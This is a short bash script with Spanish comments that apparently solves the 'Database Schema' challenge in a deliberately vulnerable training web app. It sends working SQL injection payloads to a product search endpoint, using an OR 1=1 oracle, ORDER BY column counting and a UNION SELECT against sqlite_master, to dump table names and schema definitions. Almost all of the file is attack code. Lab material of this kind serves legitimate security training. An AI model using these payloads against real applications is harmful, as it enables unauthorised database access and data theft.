#!/usr/bin/env bash
# SQLi UNION en la búsqueda: lectura del esquema de la base de datos
source "$(dirname "$0")/lib.sh"
buscar(){ req -G "$BASE/rest/products/search" --data-urlencode "q=$1"; }
echo "CONTROL zzz')) OR 1=2-- -> $(buscar "zzz')) OR 1=2--" | jq '.data|length') filas"
echo "ORACULO zzz')) OR 1=1-- -> $(buscar "zzz')) OR 1=1--" | jq '.data|length') filas"
echo "COLUMNAS ORDER BY 10 -> $(codigo -G "$BASE/rest/products/search" --data-urlencode "q=zzz')) ORDER BY 10--"), ORDER BY 11 -> $(codigo -G "$BASE/rest/products/search" --data-urlencode "q=zzz')) ORDER BY 11--")"
P="zzz')) UNION SELECT '1','2','3',name,'5',sql,NULL,'8','9','10' FROM sqlite_master WHERE sql IS NOT NULL--"
echo "ATAQUE  tablas: $(buscar "$P" | jq -r '[.data[].price]|unique|join(", ")')"
reto "Database Schema"
